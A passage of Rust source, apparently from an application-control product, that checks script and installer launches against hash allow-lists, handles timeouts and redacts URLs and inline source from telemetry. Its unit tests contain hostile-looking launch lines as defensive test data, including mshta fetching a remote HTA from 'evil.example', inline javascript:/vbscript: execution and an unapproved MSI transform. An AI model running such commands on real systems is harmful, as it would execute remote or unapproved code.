        guard_findings.retain(|g| g.guard_id != "java.unsigned_or_invalid_jar");
    }
}

fn authoritative_target_sha256(
    target: &ScriptTarget,
    identity: Option<&TargetIdentityOverride>,
    volumes: &VolumeMap,
) -> Option<String> {
    if let Some(fi) = identity.and_then(|i| i.file_identity.as_ref())
        && let Some(sha) = from_identity(fi, volumes).facts.get(Field::HashSha256)
    {
        return Some(sha.to_owned());
    }
    identity
        .and_then(|i| i.sha256.as_deref())
        .or(target.content_hash.as_deref())
        .map(str::to_owned)
}

/// Verifies that `evaluator` returns an enforced `Outcome::Allowed` via
/// `ReasonCode::ExplicitAllow` specifically through an affirmative SHA-256
/// membership match for `sha` (supporting single-digest, multi-digest, and
/// library hash-set allow rules while rejecting catch-all/context-only allows
/// and negated hash exclusions).
fn is_explicit_hash_allow(
    evaluator: &Evaluator<'_>,
    sha: &str,
    variables: &PathVariables,
    context: &EvaluationContext,
    enforce_state: &DeviceState,
    trace_id: TraceId,
) -> bool {
    let hash_only_facts = ObjectFacts::new().with(Field::HashSha256, sha);
    let subj = Subject {
        object_type: ObjectType::Script(ScriptKind::Java),
        facts: &hash_only_facts,
        variables,
        context,
    };
    let Some(dec) = evaluator.evaluate_in(&subj, enforce_state, trace_id) else {
        return false;
    };
    if dec.outcome() != Outcome::Allowed || dec.reason_code() != ReasonCode::ExplicitAllow {
        return false;
    }
    let Some(matched_rule) = dec.matched_rule() else {
        return false;
    };

    // 1. Reject catch-all or context-only allows that match without any HashSha256 fact.
    let empty_facts = ObjectFacts::new();
    let empty_subj = Subject {
        object_type: ObjectType::Script(ScriptKind::Java),
        facts: &empty_facts,
        variables,
        context,
    };
    if let Some(empty_dec) = evaluator.evaluate_in(&empty_subj, enforce_state, trace_id)
        && empty_dec.outcome() == Outcome::Allowed
        && empty_dec.matched_rule() == Some(matched_rule)
    {
        return false;
    }

    // 2. Reject negated/universal hash rules (`HashSha256 != X` / `Not(in_hash_set)`) using
    //    domain-separated cryptographic non-member probes so multi-digest positive rules
    //    (even those listing adjacent digests) still pass cleanly.
    for domain in [
        b"palisade.signed_only.non_member_probe.v1\0".as_slice(),
        b"palisade.signed_only.non_member_probe.v2\0".as_slice(),
    ] {
        let mut hasher = Sha256::new();
        hasher.update(domain);
        hasher.update(sha.as_bytes());
        let digest = hasher.finalize();
        let mut probe_sha = String::with_capacity(64);
        for b in digest {
            use std::fmt::Write as _;
            let _ = write!(&mut probe_sha, "{b:02x}");
        }
        let probe_facts = ObjectFacts::new().with(Field::HashSha256, &probe_sha);
        let probe_subj = Subject {
            object_type: ObjectType::Script(ScriptKind::Java),
            facts: &probe_facts,
            variables,
            context,
        };
        if let Some(probe_dec) = evaluator.evaluate_in(&probe_subj, enforce_state, trace_id)
            && probe_dec.outcome() == Outcome::Allowed
            && probe_dec.matched_rule() == Some(matched_rule)
        {
            return false;
        }
    }
    true
}

fn strictest_affected_mode(
    settings: &ScriptSettings,
    primary_type: &str,
    targets: &[ScriptTarget],
    guards: &[AdapterGuardFinding],
) -> EffectiveScriptMode {
    let mut strictest = resolve_mode(settings, primary_type);
    for t in targets {
        strictest = stricter_mode(strictest, resolve_mode(settings, &t.script_type));
    }
    for g in guards {
        strictest = stricter_mode(strictest, resolve_mode(settings, &g.script_type));
    }
    strictest
}

const fn stricter_mode(a: EffectiveScriptMode, b: EffectiveScriptMode) -> EffectiveScriptMode {
    if mode_rank(b) > mode_rank(a) { b } else { a }
}

const fn mode_rank(m: EffectiveScriptMode) -> u8 {
    match m {
        EffectiveScriptMode::Disabled => 0,
        EffectiveScriptMode::Audit => 1,
        EffectiveScriptMode::Enforce => 2,
    }
}

fn sanitize_guard_reasons(guards: &mut [AdapterGuardFinding], targets: &[ScriptTarget]) {
    let replacements: Vec<(&str, String)> = targets
        .iter()
        .filter(|t| {
            matches!(
                t.kind,
                TargetKind::InlineCode | TargetKind::ProtocolScript | TargetKind::Url
            ) && !t.raw.is_empty()
        })
        .map(|t| (t.raw.as_str(), telemetry_target_label(t)))
        .collect();
    if replacements.is_empty() {
        return;
    }
    for guard in guards {
        for (raw, safe) in &replacements {
            if guard.reason.contains(raw) {
                guard.reason = guard.reason.replace(raw, safe);
            }
        }
    }
}

struct TargetEvalOutcome {
    verdicts: Vec<TargetEvaluationVerdict>,
    timed_out: bool,
}

/// Preserves a completed stopping verdict when evaluation times out:
/// - A completed mandatory `Blocked` verdict ALWAYS stops execution regardless of `on_timeout`.
/// - Under `FailOpen`, any completed `Blocked` verdict stops execution so fail-open applies
///   only to unfinished targets.
#[allow(clippy::too_many_arguments)]
fn completed_block_on_timeout(
    adapter: &dyn ScriptAdapter,
    surface: EnforcementSurface,
    on_timeout: TimeoutAction,
    verdicts: &[TargetEvaluationVerdict],
    guard_findings: Vec<AdapterGuardFinding>,
    obfuscation_flags: Vec<ObfuscationFlag>,
    attribution: ScriptAttribution,
    second_look_performed: bool,
) -> Option<ScriptAdapterDecision> {
    let blocking = verdicts
        .iter()
        .find(|v| v.is_mandatory_deny && v.outcome == ScriptDecisionOutcome::Blocked)
        .or_else(|| {
            (on_timeout == TimeoutAction::FailOpen)
                .then(|| {
                    verdicts
                        .iter()
                        .find(|v| v.outcome == ScriptDecisionOutcome::Blocked)
                })
                .flatten()
        })?;
    let action = adapter.enforce(
        AdapterVerdictInput::Deny {
            rule_id: blocking.matched_rule_id.clone(),
            reason: blocking.reason.clone(),
            custom_message: None,
        },
        blocking.effective_mode,
        surface,
    );
    let outcome = outcome_from_action(&action);
    Some(ScriptAdapterDecision {
        outcome,
        action,
        script_type: blocking.script_type.clone(),
        effective_mode: blocking.effective_mode,
        matched_rule_id: blocking.matched_rule_id.clone(),
        matched_rule_name: blocking.matched_rule_name.clone(),
        guard_findings,
        obfuscation_flags,
        attribution,
        target_verdicts: verdicts.to_vec(),
        second_look_performed,
    })
}

#[allow(clippy::too_many_arguments)]
fn evaluate_targets(
    targets: &[ScriptTarget],
    target_identities: &BTreeMap<String, TargetIdentityOverride>,
    settings: &ScriptSettings,
    evaluator: &Evaluator<'_>,
    variables: &PathVariables,
    volumes: &VolumeMap,
    context: &EvaluationContext,
    device_state: &DeviceState,
    trace_id: TraceId,
    is_expired: &mut dyn FnMut() -> bool,
) -> TargetEvalOutcome {
    let mut verdicts = Vec::with_capacity(targets.len());
    for target in targets {
        if is_expired() {
            return TargetEvalOutcome {
                verdicts,
                timed_out: true,
            };
        }
        let label = telemetry_target_label(target);
        let eff = resolve_mode(settings, &target.script_type);
        if eff == EffectiveScriptMode::Disabled {
            verdicts.push(TargetEvaluationVerdict {
                target: label,
                script_type: target.script_type.clone(),
                kind: target.kind,
                effective_mode: eff,
                outcome: ScriptDecisionOutcome::Allowed,
                is_mandatory_deny: false,
                matched_rule_id: None,
                matched_rule_name: None,
                reason: "Script type enforcement mode is disabled.".to_owned(),
            });
            if is_expired() {
                return TargetEvalOutcome {
                    verdicts,
                    timed_out: true,
                };
            }
            continue;
        }

        let identity = lookup_identity(target_identities, target);
        let (object_type, facts) = build_script_object_facts(target, identity, volumes);
        let subject = Subject {
            object_type,
            facts: &facts,
            variables,
            context,
        };
        let decision_opt = evaluator.evaluate_in(&subject, device_state, trace_id);
        let Some(decision) = decision_opt else {
            verdicts.push(TargetEvaluationVerdict {
                target: label,
                script_type: target.script_type.clone(),
                kind: target.kind,
                effective_mode: eff,
                outcome: ScriptDecisionOutcome::Allowed,
                is_mandatory_deny: false,
                matched_rule_id: None,
                matched_rule_name: None,
                reason: "Policy engine returned no decision (disabled mode).".to_owned(),
            });
            if is_expired() {
                return TargetEvalOutcome {
                    verdicts,
                    timed_out: true,
                };
            }
            continue;
        };

        let matched_rule_id = decision.matched_rule().map(|r| r.rule_id.to_string());
        let matched_rule_name = decision
            .matched_rule()
            .and_then(|r| r.display_id.as_ref().map(ToString::to_string));
        let is_mandatory_deny = decision.reason_code() == ReasonCode::MandatoryDeny;
        let stops = decision.outcome().stops()
            || (decision.outcome() == Outcome::AllowedAudit && decision.would_have_been().stops());

        let (outcome, reason) = if stops {
            match eff {
                EffectiveScriptMode::Enforce if decision.outcome().stops() => (
                    ScriptDecisionOutcome::Blocked,
                    format!(
                        "Script target `{label}` denied by policy ({:?}).",
                        decision.reason_code()
                    ),
                ),
                EffectiveScriptMode::Enforce => (
                    ScriptDecisionOutcome::WouldBlock,
                    format!(
                        "Script target `{label}` audited as would-block ({:?}).",
                        decision.reason_code()
                    ),
                ),
                EffectiveScriptMode::Audit => (
                    ScriptDecisionOutcome::WouldBlock,
                    format!(
                        "Script target `{label}` would be blocked when `{}` moves to enforce.",
                        target.script_type
                    ),
                ),
                EffectiveScriptMode::Disabled => (
                    ScriptDecisionOutcome::Allowed,
                    "Script type enforcement mode is disabled.".to_owned(),
                ),
            }
        } else {
            (
                ScriptDecisionOutcome::Allowed,
                format!("Script target `{label}` allowed by policy."),
            )
        };

        verdicts.push(TargetEvaluationVerdict {
            target: label,
            script_type: target.script_type.clone(),
            kind: target.kind,
            effective_mode: eff,
            outcome,
            is_mandatory_deny,
            matched_rule_id,
            matched_rule_name,
            reason,
        });
        if is_expired() {
            return TargetEvalOutcome {
                verdicts,
                timed_out: true,
            };
        }
    }
    TargetEvalOutcome {
        verdicts,
        timed_out: false,
    }
}

fn telemetry_target_label(target: &ScriptTarget) -> String {
    match target.kind {
        TargetKind::InlineCode => {
            format!(
                "[inline_code:sha256:{}]",
                sha256_prefix8(target.raw.as_bytes())
            )
        }
        TargetKind::ProtocolScript => format!(
            "[protocol_script:sha256:{}]",
            sha256_prefix8(target.raw.as_bytes())
        ),
        TargetKind::Url => sanitize_url_for_telemetry(&target.raw),
        _ => target.raw.clone(),
    }
}

/// Strips userinfo (`user:pass@`), query (`?...`), and fragment (`#...`) from a URL
/// before placing it in exportable telemetry or guard diagnostic labels.
fn sanitize_url_for_telemetry(raw: &str) -> String {
    let trimmed = raw.trim().trim_matches('"');
    let Some(scheme_pos) = trimmed.find("://") else {
        // Fallback: strip query/fragment even on schemeless forms.
        let end = trimmed.find(['?', '#']).unwrap_or(trimmed.len());
        return trimmed[..end].to_owned();
    };
    let scheme_prefix = &trimmed[..scheme_pos + 3];
    let rest = &trimmed[scheme_pos + 3..];
    let no_qf = &rest[..rest.find(['?', '#']).unwrap_or(rest.len())];
    let (authority, path) = match no_qf.find(['/', '\\']) {
        Some(idx) => (&no_qf[..idx], &no_qf[idx..]),
        None => (no_qf, ""),
    };
    let clean_authority = match authority.rfind('@') {
        Some(at) => &authority[at + 1..],
        None => authority,
    };
    format!("{scheme_prefix}{clean_authority}{path}")
}

fn sha256_prefix8(bytes: &[u8]) -> String {
    let digest = Sha256::digest(bytes);
    let mut out = String::with_capacity(8);
    for b in &digest[..4] {
        use std::fmt::Write as _;
        let _ = write!(&mut out, "{b:02x}");
    }
    out
}

fn lookup_identity<'a>(
    map: &'a BTreeMap<String, TargetIdentityOverride>,
    target: &ScriptTarget,
) -> Option<&'a TargetIdentityOverride> {
    if let Some(ref p) = target.resolved_path
        && let Some(id) = map.get(p)
    {
        return Some(id);
    }
    if let Some(ref p) = target.path
        && let Some(id) = map.get(p)
    {
        return Some(id);
    }
    map.get(&target.raw)
}

fn resolve_mode(settings: &ScriptSettings, script_type: &str) -> EffectiveScriptMode {
    let base = ScriptTypeId::parse(script_type).map_or(
        match settings.mode {
            palisade_policy::scripts::ScriptMasterMode::Disabled => EffectiveScriptMode::Disabled,
            palisade_policy::scripts::ScriptMasterMode::Audit => EffectiveScriptMode::Audit,
            palisade_policy::scripts::ScriptMasterMode::Enforce => EffectiveScriptMode::Enforce,
        },
        |id| settings.effective_mode_for(&id).effective,
    );
    let adapter_cap = match script_type {
        ScriptTypeId::BATCH | ScriptTypeId::COMMAND => match settings.cmd.mode {
            CmdMode::Off => EffectiveScriptMode::Disabled,
            CmdMode::Audit => EffectiveScriptMode::Audit,
            CmdMode::Enforce | CmdMode::Strict => EffectiveScriptMode::Enforce,
        },
        ScriptTypeId::JAVA_ARCHIVE => match settings.java.mode {
            JavaMode::Off => EffectiveScriptMode::Disabled,
            JavaMode::Audit => EffectiveScriptMode::Audit,
            JavaMode::Enforce | JavaMode::SignedOnly => EffectiveScriptMode::Enforce,
        },
        ScriptTypeId::PYTHON => match settings.python.mode {
            PythonMode::Off => EffectiveScriptMode::Disabled,
            PythonMode::Audit => EffectiveScriptMode::Audit,
            PythonMode::Enforce | PythonMode::FileOnly => EffectiveScriptMode::Enforce,
        },
        ScriptTypeId::WINDOWS_INSTALLER | ScriptTypeId::MSU => match settings.msi.mode {
            ControlLevel::Off => EffectiveScriptMode::Disabled,
            ControlLevel::Audit => EffectiveScriptMode::Audit,
            ControlLevel::Enforce => EffectiveScriptMode::Enforce,
        },
        _ => EffectiveScriptMode::Enforce,
    };
    min_script_mode(base, adapter_cap)
}

const fn min_script_mode(a: EffectiveScriptMode, b: EffectiveScriptMode) -> EffectiveScriptMode {
    match (a, b) {
        (EffectiveScriptMode::Disabled, _) | (_, EffectiveScriptMode::Disabled) => {
            EffectiveScriptMode::Disabled
        }
        (EffectiveScriptMode::Audit, _) | (_, EffectiveScriptMode::Audit) => {
            EffectiveScriptMode::Audit
        }
        (EffectiveScriptMode::Enforce, EffectiveScriptMode::Enforce) => {
            EffectiveScriptMode::Enforce
        }
    }
}

const fn outcome_from_action(action: &AdapterAction) -> ScriptDecisionOutcome {
    match action {
        AdapterAction::Allow => ScriptDecisionOutcome::Allowed,
        AdapterAction::Deny { .. } => ScriptDecisionOutcome::Blocked,
        AdapterAction::AuditWouldBlock { .. } => ScriptDecisionOutcome::WouldBlock,
        AdapterAction::Constrained { .. } => ScriptDecisionOutcome::Constrained,
        AdapterAction::WeakEnforcement { .. } => ScriptDecisionOutcome::WeakEnforcement,
    }
}

/// Helper to surface the severity of an adapter guard or outcome (#103).
#[must_use]
pub const fn default_guard_severity(outcome: ScriptDecisionOutcome) -> GuardSeverity {
    match outcome {
        ScriptDecisionOutcome::Blocked
        | ScriptDecisionOutcome::WouldBlock
        | ScriptDecisionOutcome::WeakEnforcement
        | ScriptDecisionOutcome::TimeoutBlocked => GuardSeverity::Medium,
        ScriptDecisionOutcome::Allowed
        | ScriptDecisionOutcome::Constrained
        | ScriptDecisionOutcome::WouldConstrain
        | ScriptDecisionOutcome::UncontrolledHost
        | ScriptDecisionOutcome::TimeoutAllowed => GuardSeverity::Info,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use palisade_core::Uuid7;
    use palisade_policy::mode::{Connectivity, DeviceState};
    use palisade_policy::model::{
        Action, Criterion, Effects, EnforcementOverride, Match, Metadata, Mode, OnExpire, Operator,
        Os, Policy, PolicyDocument, PolicyId, PolicySettings, PrecedenceModel, Rule, RuleId,
        RuleMetadata, RuleSet, RuleSetId, RuleSetKind,
    };
    use palisade_policy::schema;
    use palisade_policy::scripts::ScriptMasterMode;

    fn test_uuid(n: u32) -> Uuid7 {
        let [b0, b1, b2, b3] = n.to_be_bytes();
        Uuid7::from_bytes([
            0x01, 0x94, 0x80, 0x00, 0x00, 0x00, 0x70, 0x01, 0x80, 0x00, 0x00, 0x00, b0, b1, b2, b3,
        ])
        .unwrap()
    }

    fn policy_allowing_sha(allowed_sha: &str) -> palisade_policy::validate::ValidatedPolicy {
        let rs_id = RuleSetId::from(test_uuid(1));
        let rule = Rule {
            id: RuleId::from(test_uuid(2)),
            display_id: None,
            name: "Allow approved script hash".to_owned(),
            description: None,
            enabled: true,
            activates_at: None,
            expires_at: None,
            on_expire: OnExpire::default(),
            object_types: Vec::new(),
            match_: Match::Criterion(Criterion::new(
                Field::HashSha256,
                Operator::Equals,
                [allowed_sha.to_owned()],
            )),
            catch_all: false,
            attribute: false,
            action: Action::Allow {},
            effects: Effects::default(),
            order: None,
            priority: None,
            enforcement_override: EnforcementOverride::Inherit,
            scope: None,
            metadata: RuleMetadata::default(),
        };
        let doc = PolicyDocument {
            schema_version: schema::CURRENT,
            policy: Policy {
                id: PolicyId::from(test_uuid(3)),
                name: "Script Adapter Bridge Test".to_owned(),
                description: None,
                revision: 1,
                precedence_model: PrecedenceModel::DenyWins,
                precedence_options: Default::default(),
                mode: Mode::Enforce,
                mode_options: Default::default(),
                settings: PolicySettings::default(),
                unknown: Default::default(),
                governance: Default::default(),
                perf: Default::default(),
                exclusions: Default::default(),
                rule_sets: vec![rs_id],
                scope: None,
                rule_set_scopes: Vec::new(),
                location_profiles: Vec::new(),
                confirm_permit_all: None,
                metadata: Metadata::default(),
            },
            rule_sets: vec![RuleSet {
                id: rs_id,
                name: "Allowed Scripts".to_owned(),
                description: None,
                version: None,
                kind: RuleSetKind::Allowlist,
                mandatory: false,
                os: Os::Windows,
                read_only: false,
                hidden: false,
                mode_override: None,
                allow_child_suppress: None,
                category_path: None,
                band: 0,
                rules: vec![rule],
                metadata: Metadata::default(),
            }],
        };
        doc.validate().unwrap()
    }

    #[test]
    fn bridge_allows_approved_script_and_blocks_unapproved_transform() {
        let allowed_bytes = b"MsgBox \"approved\"".to_vec();
        let allowed_sha = {
            use sha2::Digest as _;
            let d = sha2::Sha256::digest(&allowed_bytes);
            d.iter().map(|b| format!("{b:02x}")).collect::<String>()
        };
        let validated = policy_allowing_sha(&allowed_sha);
        let evaluator = Evaluator::new(&validated).unwrap();
        let bridge = ScriptFactsBridge::builtin();
        let settings = ScriptSettings {
            mode: ScriptMasterMode::Enforce,
            ..Default::default()
        };

        let mut inv = ScriptInvocation {
            pid: 500,
            start_time_ms: 1000,
            image_path: r"C:\Windows\System32\wscript.exe".to_owned(),
            command_line: r"wscript.exe C:\Scripts\good.vbs".to_owned(),
            ..Default::default()
        };
        inv.target_bytes
            .insert(r"C:\Scripts\good.vbs".to_owned(), allowed_bytes);

        let state = DeviceState {
            mode: Mode::Enforce,
            connectivity: Connectivity::Connected,
            session: None,
            lockdown: false,
        };
        let dec = bridge.evaluate(
            &inv,
            &BTreeMap::new(),
            &settings,
            &evaluator,
            &PathVariables::new(),
            &VolumeMap::default(),
            &state,
            TraceId([1; 16]),
            None,
        );
        assert_eq!(dec.outcome, ScriptDecisionOutcome::Allowed);
        assert_eq!(dec.action, AdapterAction::Allow);
        assert_eq!(dec.attribution.adapter_id, "wsh");

        // Now test MSI with approved base + UNAPPROVED .mst transform -> must block!
        let msi_inv = ScriptInvocation {
            pid: 501,
            start_time_ms: 2000,
            image_path: r"C:\Windows\System32\msiexec.exe".to_owned(),
            command_line: r"msiexec.exe /i C:\Pkg\app.msi TRANSFORMS=C:\Pkg\evil.mst".to_owned(),
            ..Default::default()
        };
        let mut ids = BTreeMap::new();
        ids.insert(
            r"C:\Pkg\app.msi".to_owned(),
            TargetIdentityOverride {
                sha256: Some(allowed_sha),
                ..Default::default()
            },
        );
        ids.insert(
            r"C:\Pkg\evil.mst".to_owned(),
            TargetIdentityOverride {
                sha256: Some("0".repeat(64)),
                ..Default::default()
            },
        );
        let msi_dec = bridge.evaluate(
            &msi_inv,
            &ids,
            &settings,
            &evaluator,
            &PathVariables::new(),
            &VolumeMap::default(),
            &state,
            TraceId([2; 16]),
            None,
        );
        assert_eq!(msi_dec.outcome, ScriptDecisionOutcome::Blocked);
        assert_eq!(msi_dec.target_verdicts.len(), 2);
        assert_eq!(
            msi_dec.target_verdicts[0].outcome,
            ScriptDecisionOutcome::Allowed
        );
        assert_eq!(
            msi_dec.target_verdicts[1].outcome,
            ScriptDecisionOutcome::Blocked
        );
    }

    #[test]
    fn second_look_allows_when_fresh_policy_trusts_script() {
        let stale_pol = policy_allowing_sha(&"a".repeat(64));
        let stale_eval = Evaluator::new(&stale_pol).unwrap();
        let fresh_sha = "b".repeat(64);
        let fresh_pol = policy_allowing_sha(&fresh_sha);
        let fresh_eval = Evaluator::new(&fresh_pol).unwrap();
        let bridge = ScriptFactsBridge::builtin();
        let settings = ScriptSettings {
            mode: ScriptMasterMode::Enforce,
            ..Default::default()
        };

        let inv = ScriptInvocation {
            pid: 600,
            start_time_ms: 3000,
            image_path: r"C:\Windows\System32\cmd.exe".to_owned(),
            command_line: r"cmd.exe /c C:\Scripts\deploy.bat".to_owned(),
            ..Default::default()
        };
        let mut ids = BTreeMap::new();
        ids.insert(
            r"C:\Scripts\deploy.bat".to_owned(),
            TargetIdentityOverride {
                sha256: Some(fresh_sha),
                ..Default::default()
            },
        );
        let state = DeviceState {
            mode: Mode::Enforce,
            connectivity: Connectivity::Connected,
            session: None,
            lockdown: false,
        };
        let refresh = || Some(&fresh_eval);
        let dec = bridge.evaluate(
            &inv,
            &ids,
            &settings,
            &stale_eval,
            &PathVariables::new(),
            &VolumeMap::default(),
            &state,
            TraceId([3; 16]),
            Some(&refresh),
        );
        assert!(dec.second_look_performed);
        assert_eq!(dec.outcome, ScriptDecisionOutcome::Allowed);
    }

    #[test]
    fn timeout_policy_fails_closed_in_enforce_and_open_when_configured() {
        let inv = ScriptInvocation {
            pid: 700,
            image_path: r"C:\Windows\System32\wscript.exe".to_owned(),
            ..Default::default()
        };
        let closed = ScriptFactsBridge::builtin();
        let d1 = closed.decide_timeout(&inv, ScriptTypeId::VBSCRIPT, EffectiveScriptMode::Enforce);
        assert_eq!(d1.outcome, ScriptDecisionOutcome::TimeoutBlocked);

        let open = ScriptFactsBridge::builtin()
            .with_timeout(TimeoutPolicy::new(500, TimeoutAction::FailOpen));
        let d2 = open.decide_timeout(&inv, ScriptTypeId::VBSCRIPT, EffectiveScriptMode::Enforce);
        assert_eq!(d2.outcome, ScriptDecisionOutcome::TimeoutAllowed);
    }

    #[test]
    fn regression_inline_telemetry_redaction_adapter_audit_mode_and_signed_only_hash_allow() {
        let bridge = ScriptFactsBridge::builtin();
        let state = DeviceState {
            mode: Mode::Enforce,
            connectivity: Connectivity::Connected,
            session: None,
            lockdown: false,
        };

        // 1. Inline protocol script source must be replaced with digest placeholder in telemetry.
        let validated = policy_allowing_sha(&"0".repeat(64));
        let evaluator = Evaluator::new(&validated).unwrap();
        let settings = ScriptSettings {
            mode: ScriptMasterMode::Enforce,
            ..Default::default()
        };
        let proto_inv = ScriptInvocation {
            pid: 710,
            image_path: r"C:\Windows\System32\mshta.exe".to_owned(),
            command_line: r"mshta.exe vbscript:MsgBox('SecretPayload123')".to_owned(),
            ..Default::default()
        };
        let proto_dec = bridge.evaluate(
            &proto_inv,
            &BTreeMap::new(),
            &settings,
            &evaluator,
            &PathVariables::new(),
            &VolumeMap::default(),
            &state,
            TraceId([4; 16]),
            None,
        );
        assert_eq!(proto_dec.outcome, ScriptDecisionOutcome::Blocked);
        assert!(
            proto_dec
                .attribution
                .target_summaries
                .iter()
                .all(|s| !s.contains("SecretPayload123"))
        );
        assert!(
            proto_dec
                .target_verdicts
                .iter()
                .all(|v| !v.target.contains("SecretPayload123")
                    && !v.reason.contains("SecretPayload123"))
        );

        // 2. Adapter-specific CmdMode::Audit downgrades enforcement to WouldBlock.
        let mut audit_cmd_settings = settings.clone();
        audit_cmd_settings.cmd.mode = palisade_policy::scripts::CmdMode::Audit;
        let cmd_inv = ScriptInvocation {
            pid: 711,
            image_path: r"C:\Windows\System32\cmd.exe".to_owned(),
            command_line: r"cmd.exe /c C:\Temp\untrusted.bat".to_owned(),
            ..Default::default()
        };
        let cmd_dec = bridge.evaluate(
            &cmd_inv,
            &BTreeMap::new(),
            &audit_cmd_settings,
            &evaluator,
            &PathVariables::new(),
            &VolumeMap::default(),
            &state,
            TraceId([5; 16]),
            None,
        );
        assert_eq!(cmd_dec.outcome, ScriptDecisionOutcome::WouldBlock);

        // 3. JavaMode::SignedOnly allows unsigned JAR when its SHA-256 is explicitly allowlisted.
        let jar_bytes = b"PK\x03\x04unsigned-approved-jar".to_vec();
        let jar_sha = {
            use sha2::Digest as _;
            let d = sha2::Sha256::digest(&jar_bytes);
            d.iter().map(|b| format!("{b:02x}")).collect::<String>()
        };
        let jar_pol = policy_allowing_sha(&jar_sha);
        let jar_eval = Evaluator::new(&jar_pol).unwrap();
        let mut java_settings = settings;
        java_settings.java.mode = palisade_policy::scripts::JavaMode::SignedOnly;
        let mut jar_inv = ScriptInvocation {
            pid: 712,
            image_path: r"C:\Java\bin\java.exe".to_owned(),
            command_line: r"java.exe -jar C:\Apps\approved.jar".to_owned(),
            ..Default::default()
        };
        jar_inv
            .target_bytes
            .insert(r"C:\Apps\approved.jar".to_owned(), jar_bytes);
        let jar_dec = bridge.evaluate(
            &jar_inv,
            &BTreeMap::new(),
            &java_settings,
            &jar_eval,
            &PathVariables::new(),
            &VolumeMap::default(),
            &state,
            TraceId([6; 16]),
            None,
        );
        assert_eq!(jar_dec.outcome, ScriptDecisionOutcome::Allowed);
    }

    #[test]
    fn regression_java_second_look_audit_guard_url_redaction_and_refresh_timeout() {
        let bridge = ScriptFactsBridge::builtin();
        let enforce_state = DeviceState {
            mode: Mode::Enforce,
            connectivity: Connectivity::Connected,
            session: None,
            lockdown: false,
        };
        let audit_state = DeviceState {
            mode: Mode::Audit,
            connectivity: Connectivity::Connected,
            session: None,
            lockdown: false,
        };
        let settings = ScriptSettings {
            mode: ScriptMasterMode::Enforce,
            ..Default::default()
        };

        // 1. Audit mode policy with no matching hash must NOT clear `java.unsigned_or_invalid_jar`.
        let stale_pol = policy_allowing_sha(&"0".repeat(64));
        let stale_eval = Evaluator::new(&stale_pol).unwrap();
        let jar_bytes = b"PK\x03\x04unsigned-jar-for-audit-check".to_vec();
        let jar_sha = {
            use sha2::Digest as _;
            let d = sha2::Sha256::digest(&jar_bytes);
            d.iter().map(|b| format!("{b:02x}")).collect::<String>()
        };
        let mut java_settings = settings.clone();
        java_settings.java.mode = palisade_policy::scripts::JavaMode::SignedOnly;
        let mut jar_inv = ScriptInvocation {
            pid: 720,
            image_path: r"C:\Java\bin\java.exe".to_owned(),
            command_line: r"java.exe -jar C:\Apps\audit.jar".to_owned(),
            ..Default::default()
        };
        jar_inv
            .target_bytes
            .insert(r"C:\Apps\audit.jar".to_owned(), jar_bytes);
        let audit_dec = bridge.evaluate(
            &jar_inv,
            &BTreeMap::new(),
            &java_settings,
            &stale_eval,
            &PathVariables::new(),
            &VolumeMap::default(),
            &audit_state,
            TraceId([7; 16]),
            None,
        );
        assert!(
            audit_dec
                .guard_findings
                .iter()
                .any(|g| g.guard_id == "java.unsigned_or_invalid_jar"),
            "audit-mode deny must not clear SignedOnly guard"
        );

        // 2. Non-mandatory `java.unsigned_or_invalid_jar` triggers second-look refresh
        //    and re-checks hash exception against the refreshed policy.
        let fresh_pol = policy_allowing_sha(&jar_sha);
        let fresh_eval = Evaluator::new(&fresh_pol).unwrap();
        let refresh_ok = || Some(&fresh_eval);
        let second_look_dec = bridge.evaluate(
            &jar_inv,
            &BTreeMap::new(),
            &java_settings,
            &stale_eval,
            &PathVariables::new(),
            &VolumeMap::default(),
            &enforce_state,
            TraceId([8; 16]),
            Some(&refresh_ok),
        );
        assert!(second_look_dec.second_look_performed);
        assert_eq!(second_look_dec.outcome, ScriptDecisionOutcome::Allowed);

        // 3. Serialized decision strips URL credentials/query AND inline protocol source
        //    from telemetry, target verdicts, AND guard reasons.
        let secret_url_inv = ScriptInvocation {
            pid: 721,
            image_path: r"C:\Windows\System32\mshta.exe".to_owned(),
            command_line: "mshta.exe https://alice:TopSecretPw@evil.example/a.hta?tok=LeakTok"
                .to_owned(),
            ..Default::default()
        };
        let url_dec = bridge.evaluate(
            &secret_url_inv,
            &BTreeMap::new(),
            &settings,
            &stale_eval,
            &PathVariables::new(),
            &VolumeMap::default(),
            &enforce_state,
            TraceId([9; 16]),
            None,
        );
        let json = serde_json::to_string(&url_dec).unwrap();
        assert!(!json.contains("TopSecretPw"), "URL password leaked: {json}");
        assert!(!json.contains("LeakTok"), "URL query leaked: {json}");

        let proto_inv = ScriptInvocation {
            pid: 722,
            image_path: r"C:\Windows\System32\mshta.exe".to_owned(),
            command_line: "mshta.exe javascript:eval('HiddenInlineSecret99')".to_owned(),
            ..Default::default()
        };
        let proto_dec = bridge.evaluate(
            &proto_inv,
            &BTreeMap::new(),
            &settings,
            &stale_eval,
            &PathVariables::new(),
            &VolumeMap::default(),
            &enforce_state,
            TraceId([10; 16]),
            None,
        );
        let proto_json = serde_json::to_string(&proto_dec).unwrap();
        assert!(
            !proto_json.contains("HiddenInlineSecret99"),
            "inline source leaked in serialized decision: {proto_json}"
        );

        // 4. Refresh closure exceeding timeout budget fails closed even when returning None.
        let slow_bridge = ScriptFactsBridge::builtin()
            .with_timeout(TimeoutPolicy::new(250, TimeoutAction::FailClosed));
        let slow_refresh = || {
            std::thread::sleep(std::time::Duration::from_millis(270));
            None
        };
        let wsh_inv = ScriptInvocation {
            pid: 723,
            image_path: r"C:\Windows\System32\wscript.exe".to_owned(),
            command_line: r"wscript.exe C:\Temp\unknown.vbs".to_owned(),
            is_admin: true,
            ..Default::default()
        };
        let timed_out = slow_bridge.evaluate(
            &wsh_inv,
            &BTreeMap::new(),
            &settings,
            &stale_eval,
            &PathVariables::new(),
            &VolumeMap::default(),
            &enforce_state,
            TraceId([11; 16]),
            Some(&slow_refresh),
        );
        assert_eq!(timed_out.outcome, ScriptDecisionOutcome::TimeoutBlocked);
    }

    #[test]
    fn regression_guard_refresh_mode_partial_mandatory_block_authoritative_jar_and_multihash() {
        let enforce_state = DeviceState {
            mode: Mode::Enforce,
            connectivity: Connectivity::Connected,
            session: None,
            lockdown: false,
        };
        let empty_pol = policy_allowing_sha(&"0".repeat(64));
        let empty_eval = Evaluator::new(&empty_pol).unwrap();

        // 1. Bare `cmd.exe` has primary type Batch (Audit) while interactive guard uses
        //    Command (Enforce): slow refresh on the stopping guard must fail closed.
        let mut mixed_cmd = ScriptSettings {
            mode: ScriptMasterMode::Enforce,
            ..Default::default()
        };
